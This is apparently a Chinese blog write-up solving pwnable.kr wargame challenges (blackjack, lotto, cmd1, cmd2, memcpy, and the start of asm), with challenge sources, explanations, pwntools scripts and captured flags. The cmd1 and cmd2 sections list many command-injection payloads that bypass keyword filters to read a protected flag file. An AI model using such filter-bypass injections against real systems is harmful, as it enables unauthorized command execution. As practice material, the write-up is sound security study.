                  {
                      printf("\nDealer Has Went Over!. You Win!\n");
                      won = won+1;
                      cash = cash+bet;
                      printf("\nYou have %d Wins and %d Losses. Awesome!\n", won, loss);
                      dealer_total=0;
                      askover();
                  }
             }
             if((choice3=='S') || (choice3=='s')) // If Stay, does not continue
             {
                printf("\nYou Have Chosen to Stay at %d. Wise Decision!\n", player_total);
                stay();
             }
          }
             i++; //While player total and dealer total are less than 21, re-do while loop
     } // End While Loop
} // End Function

void dealer() //Function to play for dealer AI
{
     int z;

     if(dealer_total<17)
     {
      srand((unsigned) time(NULL) + 1); //Generates random seed for rand() function
      z=rand()%13+1;
      if(z<=10) //If random number generated is 10 or less, keep that value
      {
         d=z;

      }

      if(z>11) //If random number generated is more than 11, change value to 10
      {
         d=10;
      }

      if(z==11) //If random number is 11(Ace), change value to 11 or 1 depending on dealer total
      {
         if(dealer_total<=10)
         {
             d=11;
         }

         else
         {
             d=1;
         }
      }
     dealer_total = dealer_total + d;
     }

     printf("\nThe Dealer Has a Total of %d", dealer_total); //Prints dealer total

} // End Function

void stay() //Function for when user selects 'Stay'
{
     dealer(); //If stay selected, dealer continues going
     if(dealer_total>=17)
     {
      if(player_total>=dealer_total) //If player's total is more than dealer's total, win
      {
         printf("\nUnbelievable! You Win!\n");
         won = won+1;
         cash = cash+bet;
         printf("\nYou have %d Wins and %d Losses. Awesome!\n", won, loss);
         dealer_total=0;
         askover();
      }
      if(player_total<dealer_total) //If player's total is less than dealer's total, loss
      {
         printf("\nDealer Has the Better Hand. You Lose.\n");
         loss = loss+1;
         cash = cash - bet;
         printf("\nYou have %d Wins and %d Losses. Awesome!\n", won, loss);
         dealer_total=0;
         askover();
      }
      if(dealer_total>21) //If dealer's total is more than 21, win
      {
         printf("\nUnbelievable! You Win!\n");
         won = won+1;
         cash = cash+bet;
         printf("\nYou have %d Wins and %d Losses. Awesome!\n", won, loss);
         dealer_total=0;
         askover();
      }
     }
     else
     {
         stay();
     }

} // End Function

void cash_test() //Test for if user has cash remaining in purse
{
     if (cash <= 0) //Once user has zero remaining cash, game ends and prompts user to play again
     {
        printf("You Are Bankrupt. Game Over");
        cash = 500;
        askover();
     }
     if (cash > 1000000){
     	FILE* fp=fopen("flag", "r");
	char buf[100];
	memset(buf, 0, 100);
	fread(buf, 1, 100, fp);
	printf("%s\n", buf);
	fclose(fp);
     }
} // End Function

int betting() //Asks user amount to bet
{
 printf("\n\nEnter Bet: $");
 scanf("%d", &bet);

 if (bet > cash) //If player tries to bet more money than player has
 {
        printf("\nYou cannot bet more money than you have.");
        printf("\nEnter Bet: ");
        scanf("%d", &bet);
        return bet;
 }
 else return bet;
} // End Function

void askover() // Function for asking player if they want to play again
{
    char choice1;

     printf("\nWould You Like To Play Again?");
     printf("\nPlease Enter Y for Yes or N for No\n");
     scanf("\n%c",&choice1);

    while((choice1!='Y') && (choice1!='y') && (choice1!='N') && (choice1!='n')) // If invalid choice entered
    {
        printf("\n");
        printf("Incorrect Choice. Please Enter Y for Yes or N for No.\n");
        scanf("%c",&choice1);
    }

    if((choice1 == 'Y') || (choice1 == 'y')) // If yes, continue.
    {
            printf("\033[2J\033[1;1H");
            play();
    }

    else if((choice1 == 'N') || (choice1 == 'n')) // If no, exit program
    {
        fileresults();
        printf("\nBYE!!!!\n\n");
        printf("\033[2J\033[1;1H");
        exit(0);
    }
    return;
} // End function

void fileresults() //Prints results into Blackjack.txt file in program directory
{
     return;
} // End Function
```

21点游戏，没玩过，问了下豆包才知道。每人两张牌，越接近21越大，21是最大牌。超过21点爆掉直接输。发完牌可以选择是否抽牌，还是不抽。
这里不用看代码了，逻辑漏洞，没有检测负数情况。就直接下注一个负数就行，输掉，就给我们很多钱，参考《宁波市第八届网络安全大赛决赛Writeup》Easy_shop那题
由于题目说百万富翁，这里下注`-9999999`，输掉就行，然后继续游戏，弹出 flag
flag：`Woohoo_I_am_now_a_MILL10NAIRE!`

### lotto

> Mommy! I made a lotto program for my homework.
> do you want to play?
>
> ssh [lotto@pwnable.kr](mailto:lotto@pwnable.kr)
> -p2222 (pw:guest)

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>

unsigned char submit[6];

void play(){

        int i;
        printf("Submit your 6 lotto bytes : ");
        fflush(stdout);

        int r;
        r = read(0, submit, 6);

        printf("Lotto Start!\n");
        //sleep(1);

        // generate lotto numbers
        int fd = open("/dev/urandom", O_RDONLY);
        if(fd==-1){
                printf("error. tell admin\n");
                exit(-1);
        }
        unsigned char lotto[6];
        if(read(fd, lotto, 6) != 6){
                printf("error2. tell admin\n");
                exit(-1);
        }
        for(i=0; i<6; i++){
                lotto[i] = (lotto[i] % 45) + 1;         // 1 ~ 45
        }
        close(fd);

        // calculate lotto score
        int match = 0, j = 0;
        for(i=0; i<6; i++){
                for(j=0; j<6; j++){
                        if(lotto[i] == submit[j]){
                                match++;
                        }
                }
        }

        // win!
        if(match == 6){
                setregid(getegid(), getegid());
                system("/bin/cat flag");
        }
        else{
                printf("bad luck...\n");
        }

}

void help(){
        printf("- nLotto Rule -\n");
        printf("nlotto is consisted with 6 random natural numbers less than 46\n");
        printf("your goal is to match lotto numbers as many as you can\n");
        printf("if you win lottery for *1st place*, you will get reward\n");
        printf("for more details, follow the link below\n");
        printf("http://www.nlotto.co.kr/counsel.do?method=playerGuide#buying_guide01\n\n");
        printf("mathematical chance to win this game is known to be 1/8145060.\n");
}

int main(int argc, char* argv[]){

        // menu
        unsigned int menu;

        while(1){

                printf("- Select Menu -\n");
                printf("1. Play Lotto\n");
                printf("2. Help\n");
                printf("3. Exit\n");

                scanf("%d", &menu);

                switch(menu){
                        case 1:
                                play();
                                break;
                        case 2:
                                help();
                                break;
                        case 3:
                                printf("bye\n");
                                return 0;
                        default:
                                printf("invalid menu\n");
                                break;
                }
        }
        return 0;
}
```

做到这题才发现不用关闭终端去重新连接，直接`su lotto`，然后`cd ~`就行。。。
彩票游戏，猜数字，要跟随机数一样，然后计算分数。关键是这个计分，两层循环，是把彩票值与输入值挨个对比，对一个加1分。满6分就赢了。
思路是输入6个一样的值，如果蒙对一个，挨个对比导致对6个加6分。
这样蒙对的概率就从`1/8145060`降到`2/15`，
脚本：

```python
from pwn import *
context.log_level= 'debug'
io = process('/home/lotto/lotto')

for i in range(0,100):
    io.sendlineafter(b"3. Exit",'1')
    io.sendafter(b" :",p8(8)*6)
    io.recvuntil('bad luck...')

io.interactive()
```

老是搞错，字面量和字节。这里一个8就是一个字节，是\x08，所以用p8打包，两字节用p16，以此类推。
debug模式非常方便看接收和发送。read读取输入，可以用send()和sendline()，fgets和scanf必须用sendline

flag：`Sorry_mom_1_Forgot_to_check_duplicates`

### cmd1

> Mommy! what is PATH environment in Linux?
>
> ssh [cmd1@pwnable.kr](mailto:cmd1@pwnable.kr)
> -p2222 (pw:guest)

```c
#include <stdio.h>
#include <string.h>

int filter(char* cmd){
        int r=0;
        r += strstr(cmd, "flag")!=0;
        r += strstr(cmd, "sh")!=0;
        r += strstr(cmd, "tmp")!=0;
        return r;
}
int main(int argc, char* argv[], char** envp){
        putenv("PATH=/thankyouverymuch");
        if(filter(argv[1])) return 0;
        setregid(getegid(), getegid());
        system( argv[1] );
        return 0;
}
```

代码很简单，设置环境变量，路径为无效路径，`PATH`是 Linux 找命令的路径，改成无效路径后，`ls、cat`等默认命令都无法直接调用。把参数过滤一遍，命中一次敏感词计数器就加1，计数器=0，也就是绕过才行。这里通过绝对路径读flag就可以了，过滤flag就用问号星号代替。

```console
cmd1@ubuntu:~$ ./cmd1 "/bin/cat fla?"
PATH_environment?_Now_I_really_g3t_it,_mommy!
cmd1@ubuntu:~$ ./cmd1 "/bin/cat f*"
PATH_environment?_Now_I_really_g3t_it,_mommy!
```

flag：`PATH_environment?_Now_I_really_g3t_it,_mommy!`

### cmd2

> Daddy bought me a system command shell.
> but he put some filters to prevent me from playing with it without his permission&mldr;
> but I wanna play anytime I want!
>
> ssh [cmd2@pwnable.kr](mailto:cmd2@pwnable.kr)
> -p2222 (pw:flag of cmd1)

密码是 cmd1 的flag：`PATH_environment?_Now_I_really_g3t_it,_mommy!`

```c
#include <stdio.h>
#include <string.h>

// 加强过滤
int filter(char* cmd){
        int r=0;
        r += strstr(cmd, "=")!=0;
        r += strstr(cmd, "PATH")!=0;
        r += strstr(cmd, "export")!=0;
        r += strstr(cmd, "/")!=0;
        r += strstr(cmd, "`")!=0;
        r += strstr(cmd, "flag")!=0;
        return r;
}

// 清空所有环境变量
extern char** environ;
void delete_env(){
        char** p;
        for(p=environ; *p; p++) memset(*p, 0, strlen(*p));
}

int main(int argc, char* argv[], char** envp){
        delete_env();
        putenv("PATH=/no_command_execution_until_you_become_a_hacker");
        if(filter(argv[1])) return 0;
        printf("%s\n", argv[1]);
        setregid(getegid(), getegid());
        system( argv[1] );
        return 0;
}
```

tips：
参数是可执行的那种的话，单引号跟双引号是不一样的：

> ./test ‘(echo abc)’
> argv[1] = $(echo abc)
>
> ./test “(echo abc)”
> argv[1] = abc
>
> 单引号会原样传递命令，而不执行它。
> 双引号会先执行命令，然后将命令的输出传递出去（无法传递给过滤器）。

`printf` 是 shell 内置命令，不需要 / 路径、不需要 PATH，直接能用，语法是`printf "格式字符串" 参数1 参数2 参数3...`，参数以`\`开头代表是转义。
这里贴[Abdallah Elshinbary ↗](https://n1ght-w0lf.github.io/binary%20exploitation/cmd2/)
的wp，他是用八进制绕过的：

```bash
./cmd2 '$(printf "%bbin%bcat %s%s" "\57" "\57" "fl" "ag")'
```

这里发现并不需要拆flag，同样用问号就行：

```bash
./cmd2 '$(printf "%bbin%bcat fla?" "\57" "\57")'
```

另外给了一种很酷的解法：

```console
cmd2@ubuntu:~$ ./cmd2 '$(read x; echo $x)'
$(read x; echo $x)
/bin/cat flag
Shell_variables_can_be_quite_fun_to_play_with!
```

先read等待我的输入，然后`$`执行我输入的内容。最后echo打印。

从[Aloxaf ↗](https://www.aloxaf.com/2018/05/pwnablekr_toddlers_bottle/#%E5%A4%A7%E4%BD%AC%E4%BB%AC%E7%9A%84%E8%A7%A3%E6%B3%95)
抄了一段：

```bash
./cmd2 "read b < fl\ag; echo \$b"
# 妙啊, 利用转义符巧妙地避开了过滤

cd / && /home/cmd2/cmd2 '$(pwd)"bin"$(pwd)cat $(pwd)"home"$(pwd)"cmd2"$(pwd)"fl""ag"'
# woc, NBNB. 没有反斜杠, 我们就创造反斜杠...

./cmd2 "command -p cat fla*"
# 涨知识了, 膜

./cmd2 '$(echo "\057\0142\0151\0156\057\0143\0141\0164\040\0146\0154\0141\0147")'
# 社会社会

mkdir /tmp/ca
ln -s /bin/cat /tmp/cat
cd /tmp/ca
ln -s /home/cmd2/flag f
/home/cmd2/cmd2 "\${PWD}t f"
# 全部建symbolic link

/home/cmd2/cmd2 'set -s'
/bin/cat /home/cmd2/flag
# 愣是没看懂

./cmd2 '$(printf \\057bin\\057cat) fl""ag'

./cmd2 '$(printf "%b%c%c%c%b%c%c%c%b%b%b%c%c%c%c" "\57" "b" "i" "n" "\57" "c" "a" "t" "\40" "\56" "\57" "f" "l" "a" "g")'

echo "/bin/cat flag" | ./cmd2 "read myvar; command \$myvar"

./cmd2 'echo $($(cd .. && cd .. && pwd)bin$(cd .. && cd .. && pwd)cat fla*)'
```

### memcpy

> Are you tired of hacking?, take some rest here.
> Just help me out with my small experiment regarding memcpy performance.
> after that, flag is yours.
>
> ssh [memcpy@pwnable.kr](mailto:memcpy@pwnable.kr)
> -p2222 (pw:guest)

```c
// gcc -o memcpy memcpy.c -m32 -lm
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>
#include <sys/mman.h>
#include <math.h>

// 读取时间戳计数器，但实现错误，无法正常工作
unsigned long long rdtsc(){
        asm("rdtsc");
}

// 慢复制，逐位赋值
char* slow_memcpy(char* dest, const char* src, size_t len){
        int i;
        for (i=0; i<len; i++) {
                dest[i] = src[i];
        }
        return dest;
}

// 快复制
char* fast_memcpy(char* dest, const char* src, size_t len){
        size_t i;
        // 64-byte block fast copy
        // 大块的
        if(len >= 64){
		        // 计算多少个大块
                i = len / 64;
                // 剩余不足64字节的长度（等价 len % 64）
                len &= (64-1);
                // 循环拷贝所有64字节块
                while(i-- > 0){
		                // SSE 指令集，__volatile__是关闭编译器优化
                        __asm__ __volatile__ (
                        "movdqa (%0), %%xmm0\n"
                        "movdqa 16(%0), %%xmm1\n"
                        "movdqa 32(%0), %%xmm2\n"
                        "movdqa 48(%0), %%xmm3\n"
                        "movntps %%xmm0, (%1)\n"
                        "movntps %%xmm1, 16(%1)\n"
                        "movntps %%xmm2, 32(%1)\n"
                        "movntps %%xmm3, 48(%1)\n"
                        ::"r"(src),"r"(dest):"memory");
                        dest += 64;
                        src += 64;
                }
        }

        // byte-to-byte slow copy
        // 小块数据：逐字节慢速拷贝
        if(len) slow_memcpy(dest, src, len);
        return dest;
}

int main(void){

        setvbuf(stdout, 0, _IONBF, 0);
        setvbuf(stdin, 0, _IOLBF, 0);

        printf("Hey, I have a boring assignment for CS class.. :(\n");
        printf("The assignment is simple.\n");

        printf("-----------------------------------------------------\n");
        printf("- What is the best implementation of memcpy?        -\n");
        printf("- 1. implement your own slow/fast version of memcpy -\n");
        printf("- 2. compare them with various size of data         -\n");
        printf("- 3. conclude your experiment and submit report     -\n");
        printf("-----------------------------------------------------\n");

        printf("This time, just help me out with my experiment and get flag\n");
        printf("No fancy hacking, I promise :D\n");

        unsigned long long t1, t2;
        int e;
        char* src;
        char* dest;
        unsigned int low, high;
        unsigned int size;
        // allocate memory
        // 分配内存：用 mmap 申请匿名内存（操作系统级分配，不使用用户态堆）
        // mmap不是普通 malloc。大小：0x4000 = 16KB，0x2000 = 8KB
        // 权限 7 = 可读 + 可写 + 可执行（实验用，不安全）
        // MAP_ANONYMOUS：不关联文件，纯粹申请内存
        char* cache1 = mmap(0, 0x4000, 7, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
        char* cache2 = mmap(0, 0x4000, 7, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
        src = mmap(0, 0x2000, 7, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);

        size_t sizes[10];
        int i=0;

        // setup experiment parameters
        // 设置实验参数：让用户输入 10 组不同大小的拷贝长度
        for(e=4; e<14; e++){    // 2^13 = 8K
                low = pow(2,e-1);
                high = pow(2,e);
                printf("specify the memcpy amount between %d ~ %d : ", low, high);
                scanf("%d", &size);
                if( size < low || size > high ){
                        printf("don't mess with the experiment.\n");
                        exit(0);
                }
                // 把每次输入的大小放进sizes数组
                sizes[i++] = size;
        }

        sleep(1);
        printf("ok, lets run the experiment with your configuration\n");
        sleep(1);

        // run experiment
        // 开始实验，把所有输入的大小都用两种复制方式，计算时长。
        for(i=0; i<10; i++){
                size = sizes[i];
                printf("experiment %d : memcpy with buffer size %d\n", i+1, size);
                dest = malloc( size );

                memcpy(cache1, cache2, 0x4000);         // to eliminate cache effect
                t1 = rdtsc();
                slow_memcpy(dest, src, size);           // byte-to-byte memcpy
                t2 = rdtsc();
                printf("ellapsed CPU cycles for slow_memcpy : %llu\n", t2-t1);

                memcpy(cache1, cache2, 0x4000);         // to eliminate cache effect
                t1 = rdtsc();
                fast_memcpy(dest, src, size);           // block-to-block memcpy
                t2 = rdtsc();
                printf("ellapsed CPU cycles for fast_memcpy : %llu\n", t2-t1);
                printf("\n");
        }

        printf("thanks for helping my experiment!\n");
        printf("flag : [erased here. get it from server]\n");
        return 0;
}
```

```
the compiled binary of "memcpy.c" source code (with real flag) will be executed under memcpy_pwn privilege if you connect to port 9022.
execute the binary by connecting to daemon(nc 0 9022).

nc 0 2000 if service is down
```

```perl
#!/usr/bin/perl
use Socket;
$port = 9022;
@exec = ("/home/memcpy_pwn/memcpy");
socket(SERVER, PF_INET, SOCK_STREAM, 6);
setsockopt(SERVER, SOL_SOCKET, SO_REUSEADDR, pack("l", 1));
bind(SERVER, sockaddr_in($port, INADDR_ANY));
listen(SERVER,SOMAXCONN);
$SIG{"CHLD"} = "IGNORE";
while($addr = accept CLIENT, SERVER){
    $| = 1;
    ($port, $packed_ip) = sockaddr_in($addr);
    $datestring = localtime();
    $ip = inet_ntoa($packed_ip);
    print "$ip: $port connected($datestring)\n";
    fork || do {
        $| = 1;
        close SERVER;
        open STDIN,  "<&CLIENT";
        open STDOUT, ">&CLIENT";
        open STDERR, ">&CLIENT";
        close CLIENT;
        exec @exec;
        exit 0;
    };
    close CLIENT;
}
close SERVER;
```

```dockerfile
FROM ubuntu:16.04

RUN dpkg --add-architecture i386 && \
    apt update && \
    apt install -y gcc-multilib libc6:i386 lib32stdc++6 lib32z1 gdb file net-tools

RUN apt-get install -y perl

RUN useradd -u 1089 -m memcpy_pwn

COPY memcpy.c /home/memcpy_pwn/memcpy.c
COPY super.pl /home/memcpy_pwn/super.pl

RUN chown root:memcpy_pwn /home/memcpy_pwn/memcpy.c /home/memcpy_pwn/super.pl
WORKDIR /home/memcpy_pwn
RUN gcc -o memcpy memcpy.c -m32 -lm
RUN chown root:memcpy_pwn /home/memcpy_pwn/memcpy
RUN chmod 550 /home/memcpy_pwn/memcpy
RUN chmod 550 /home/memcpy_pwn/super.pl

USER memcpy_pwn
WORKDIR /home
CMD ["perl", "/home/memcpy_pwn/super.pl"]
```

好多文件，首先要读懂那个c文件。就是做实验，对比两种复制块的方法，哪一种更快。
为什么用 mmap？为了避开 malloc 缓存、避开用户态内存管理，获得最干净、最稳定的内存，保证实验准确。

服务器上才有flag，我们输入十次看看，像白给的。

```
This time, just help me out with my experiment and get flag
No fancy hacking, I promise :D
specify the memcpy amount between 8 ~ 16 : 10
specify the memcpy amount between 16 ~ 32 : 20
specify the memcpy amount between 32 ~ 64 : 40
specify the memcpy amount between 64 ~ 128 : 80
specify the memcpy amount between 128 ~ 256 : 200
specify the memcpy amount between 256 ~ 512 : 400
specify the memcpy amount between 512 ~ 1024 : 800
specify the memcpy amount between 1024 ~ 2048 : 1500
specify the memcpy amount between 2048 ~ 4096 : 3000
specify the memcpy amount between 4096 ~ 8192 : 6000
ok, lets run the experiment with your configuration
experiment 1 : memcpy with buffer size 10
ellapsed CPU cycles for slow_memcpy : 2382
ellapsed CPU cycles for fast_memcpy : 352

experiment 2 : memcpy with buffer size 20
ellapsed CPU cycles for slow_memcpy : 454
ellapsed CPU cycles for fast_memcpy : 510

experiment 3 : memcpy with buffer size 40
ellapsed CPU cycles for slow_memcpy : 764
ellapsed CPU cycles for fast_memcpy : 736

experiment 4 : memcpy with buffer size 80
ellapsed CPU cycles for slow_memcpy : 1488
```

不知道为什么卡在第四个实验，明明都是符合条件的。代码开头给了编译指令，这里编译，并且运行，发现是正常的。难道本地编译器做了优化吗？`Dockerfile`和`super.pl`都是部署靶机环境的，排查发现，靶机是ubuntu 22.04，而目标是ubuntu 16.04编译的。

```console
memcpy@ubuntu:~$ lsb_release -a
No LSB modules are available.
Distributor ID: Ubuntu
Description:    Ubuntu 22.04.5 LTS
Release:        22.04
Codename:       jammy
memcpy@ubuntu:~$ head -n 1 Dockerfile
FROM ubuntu:16.04
```

我物理机是windows，用了各种方法用16.04的libc编译都不成功，只好新建虚拟机，编译完如下：

```console
u@ubuntu:~/Desktop/test$ ./memcpy
Hey, I have a boring assignment for CS class.. :(
The assignment is simple.
-----------------------------------------------------
- What is the best implementation of memcpy?        -
- 1. implement your own slow/fast version of memcpy -
- 2. compare them with various size of data         -
- 3. conclude your experiment and submit report     -
-----------------------------------------------------
This time, just help me out with my experiment and get flag
No fancy hacking, I promise :D
specify the memcpy amount between 8 ~ 16 : 10
specify the memcpy amount between 16 ~ 32 : 20
specify the memcpy amount between 32 ~ 64 : 40
specify the memcpy amount between 64 ~ 128 : 80
specify the memcpy amount between 128 ~ 256 : 200
specify the memcpy amount between 256 ~ 512 : 400
specify the memcpy amount between 512 ~ 1024 : 800
specify the memcpy amount between 1024 ~ 2048 : 1600
specify the memcpy amount between 2048 ~ 4096 : 3200
specify the memcpy amount between 4096 ~ 8192 : 5000
ok, lets run the experiment with your configuration
experiment 1 : memcpy with buffer size 10
ellapsed CPU cycles for slow_memcpy : 5104
ellapsed CPU cycles for fast_memcpy : 520

experiment 2 : memcpy with buffer size 20
ellapsed CPU cycles for slow_memcpy : 714
ellapsed CPU cycles for fast_memcpy : 828

experiment 3 : memcpy with buffer size 40
ellapsed CPU cycles for slow_memcpy : 812
ellapsed CPU cycles for fast_memcpy : 832

experiment 4 : memcpy with buffer size 80
ellapsed CPU cycles for slow_memcpy : 1430
Segmentation fault (core dumped)
u@ubuntu:~/Desktop/test$ ldd memcpy
	linux-gate.so.1 =>  (0xf7f42000)
	libm.so.6 => /lib32/libm.so.6 (0xf7ed1000)
	libc.so.6 => /lib32/libc.so.6 (0xf7d1d000)
	/lib/ld-linux.so.2 (0xf7f44000)
```

出现了段错误，卡在第四个实验，与远程环境一致。

> 这里如果把16.04上编译的程序放到靶机或者自己的22.04上会发现程序正常，因为程序是动态链接，22.04的libc优化了这个错误。
>
> 所以编译的时候加上`-static`参数，这样程序就把16.04的libc编写进去。于是在高版本机器上也可以复现错误了。
>
> 如果不用这种方法，可以通过`patchelf`来修改二进制程序的链接加载，但是需要手动指定旧版本libc的路径。

{: .prompt-tip }

gdb运行到错误的地方，如下：

```console
 ► 0x80488ed <fast_memcpy+52>    movntps xmmword ptr [edx], xmm0
   0x80488f0 <fast_memcpy+55>    movntps xmmword ptr [edx + 0x10], xmm1
   0x80488f4 <fast_memcpy+59>    movntps xmmword ptr [edx + 0x20], xmm2
   0x80488f8 <fast_memcpy+63>    movntps xmmword ptr [edx + 0x30], xmm3
```

查到`movntps`：

> 使用非临时提示将源操作数（第二个操作数）中的压缩单精度浮点值移动到目标操作数（第一个操作数），以防止在写入内存时对数据进行缓存。源操作数为 XMM 寄存器、YMM 寄存器或 ZMM 寄存器，假定其中包含压缩单精度浮点值。目标操作数为 128 位、256 位或 512 位的内存位置。内存操作数必须按 16 字节（128 位版本）、32 字节（VEX.256 编码版本）或 64 字节（EVEX.512 编码版本）边界对齐，否则将产生通用保护异常 (#GP)。
> [https://www.felixcloutier.com/x86/movntps ↗](https://www.felixcloutier.com/x86/movntps)
> {: .prompt-info }

MOVNTPS的错误码释义：
[https://c9x.me/x86/html/file_module_x86_id_197.html ↗](https://c9x.me/x86/html/file_module_x86_id_197.html)

| 错误码 | 释义 |
| --- | --- |
| #GP(0) | For an illegal memory operand effective address in the CS, DS, ES, FS or GS segments. If a memory operand is not aligned on a 16-byte boundary, regardless of segment. |
| #SS(0) | For an illegal address in the SS segment. |
| #PF(fault-code) | For a page fault. |
| #NM | If TS in CR0 is set. |

注意，movntps只检测dest指针是否对齐，而上一步的movdqa 检测src指针是否对齐。

查看当前指令目标寄存器保存的地址：

```console
pwndbg> info registers edx
edx            0x80f1538           135206200
```

当前指令是xmmword，代表16字节对齐，ymm是32字节对齐，zmm是64字节对齐。为什么需要16字节对齐？因为xmm寄存器就是存16字节数据的，`movntps` 一次写入 **16字节（128位）**，CPU 为了效率，要求这16字节必须**从一个16倍数的地址开始**：比如`0x80f1530`，第二块是`0x80f1540`，SSE 指令集为了极致速度不能跨块。

这里很明显没有16字节对齐，所以解出这道题的关键就是输入大小刚好的块，让开辟的所有chunk都是16字节对齐的。
[堆相关数据结构 ↗](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/heap-structure/)

> 当一个 `chunk` 处于使用状态时，它的下一个 `chunk` 的 prev_size 域无效，所以下一个 `chunk` 的该部分也可以被当前 chunk 使用。**这就是 chunk 中的空间复用。**

```
chunk-> +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
        |             Size of previous chunk, if unallocated (P clear)  |
        +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
        |             Size of chunk, in bytes                     |A|M|P|
  mem-> +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
        |             User data starts here...                          .
        .                                                               .
        .             (malloc_usable_size() bytes)                      .
next    .                                                               |
chunk-> +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
        |             (size of chunk, but used for application data)    |
        +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
        |             Size of next chunk, in bytes                |A|0|1|
        +-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

glibc ptmalloc 计算 chunk 实际大小的源码，向上取整：

```c
#define MALLOC_ALIGNMENT (2 * SIZE_SZ) // 对齐单位 = 2 * SIZE_SZ
#define MALLOC_ALIGN_MASK (MALLOC_ALIGNMENT - 1) // 对齐掩码 = 对齐单位-1

// 跟最小空间比较
#define request2size(req)                                         \
  (((req) + SIZE_SZ + MALLOC_ALIGN_MASK < MINSIZE)  ?             \
   MINSIZE :                                                      \
   ((req) + SIZE_SZ + MALLOC_ALIGN_MASK) & ~MALLOC_ALIGN_MASK)
```

解释一下符号含义：

| 符号 | 含义 | 32位 | 64位 |
| --- | --- | --- | --- |
| req | 用户申请的字节数 | \ | \ |
| SIZE_SZ | 指针大小 | 4 | 8 |
| 2 * SIZE_SZ | chunk最小对齐单位(M) | 8 | 16 |

注意这里的逻辑是空间复用的情况，本来实际chunk大小是`req + SIZE_SZ + SIZE_SZ`，但是由于复用，chunk可以侵占下一个chunk的prev_size，所以只需要给他一个`SIZE_SZ`，它不够了会去占用的。

64位系统上，这个函数等价于`chunk_size = (req + SIZE_SZ + 15) & ~15`，这行代码等价于`chunk_size = ceil((req + SIZE_SZ) / 16) * 16`，这是数学原理，目的是向上取整到16的倍数。

回到这题，32位系统，公式变成：`chunk_size = (req + 4 + 7) & ~7`，假如申请8空间，chunk_size=16，刚好对齐。假如申请16空间，chunk_size = 24，24 只是 8 的倍数，不是 16 的倍数。那为什么这道题输入24并没有崩溃，而且后面几个实验才崩溃呢？
因为堆分配在堆初始化后，往往是从0x08开始，这是堆的初始偏移。为什么？

在 x86 (32位) 系统上，为了支持 double 等类型，malloc 保证返回的地址至少是 8字节对齐 的。而在 x86_64 (64位) 系统上，为了支持 long double 或 SSE 指令集，它保证返回的地址是 16字节对齐的。但是由于堆初始化等等问题，32位系统就已经是0x08开头

chunk实际地址与指针地址不是一个概念，指令验证的16字节对齐，是验证指针地址的。而指针地址，指向的是用户区域user data开始的地址，并非chunk地址，我画了一张图：

```
    0x08───►┌─────────┐
            │prev_size│
            ├─────────┤
            │  size   │
    0x10───►├─────────┤◄───src pointer
            │   req   │
            │         │
            │ 8 bytes │
    0x18───►├─────────┤
            │prev_size│
            ├─────────┤
            │  size   │
    0x20───►├─────────┤◄───dest pointer
            │   req   │
            │         │
            │ 24 bytes│
            │         │
            │         │
            └─────────┘
```

这里可以看出两个指针都是对齐的。
关于这里的复用，第一次输入8，公式计算出实际大小为16，可用空间是12（包括了下一块的prev_size）,由于我只用8字节，所以prev_size并没有侵占。但如果输入12，公式计算实际大小依然是16，上图完全不会变化，只是在程序运行的时候写数据会侵占第二块的prev_size而已。
这题已经很明显了，我输入的数据，必须对齐，而且要考虑堆初始地址的0x8偏移，所以填入的所有区块大小都应该满足`16 * n + 8`。
那么生成这10个数就很好写了，因为给的区间就是`2 ^ e-1`到`2 ^ e`之间，e还是从4开始取的。第一个区间是8-16，后面的区间是16-32……，除了第一个外，后面的区间左端点必然都是16的倍数，那么脚本除了第一个外，都写 `(2 ^ e-1) + 8`就行了。
解题脚本：

```python
from pwn import *

io = remote('localhost' , 9022)
io.sendlineafter(b'8 ~ 16 : ',str(8).encode())
for e in range(5,14):
    m = pow(2,e-1)+8
    io.sendlineafter(b' : ',str(m).encode())

print(io.recvall().decode())
```

那么短的脚本背后是那么多的知识储备。
flag：`b0thers0m3_m3m0ry_4lignment`

### asm

> Mommy! I think I know how to make shellcode
>
> ssh [asm@pwnable.kr](mailto:asm@pwnable.kr)
> -p2222 (pw: guest)

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <seccomp.h>
#include <sys/prctl.h>
#include <fcntl.h>
#include <unistd.h>

#define LENGTH 128

void sandbox(){
		// 初始化 seccomp 过滤器，默认动作是 KILL。如果程序尝试调用任何未被显式允许的系统调用，内核会立即终止该进程（发送 SIGSYS）
        scmp_filter_ctx ctx = seccomp_init(SCMP_ACT_KILL);
        if (ctx == NULL) {
                printf("seccomp error\n");
                exit(0);
        }
		// 允许的系统调用白名单
        seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(open), 0);
        seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(read), 0);
        seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(write), 0);
        seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(exit), 0);
        seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(exit_group), 0);
		// 将配置加载到内核
        if (seccomp_load(ctx) < 0){
                seccomp_release(ctx);
                printf("seccomp error\n");
                exit(0);
        }
        seccomp_release(ctx);
}

char stub[] = "\x48\x31\xc0\x48\x31\xdb\x48\x31\xc9\x48\x31\xd2\x48\x31\xf6\x48\x31\xff\x48\x31\xed\x4d\x31\xc0\x4d\x31\xc9\x4d\x31\xd2\x4d\x31\xdb\x4d\x31\xe4\x4d\x31\xed\x4d\x31\xf6\x4d\x31\xff";
unsigned char filter[256];
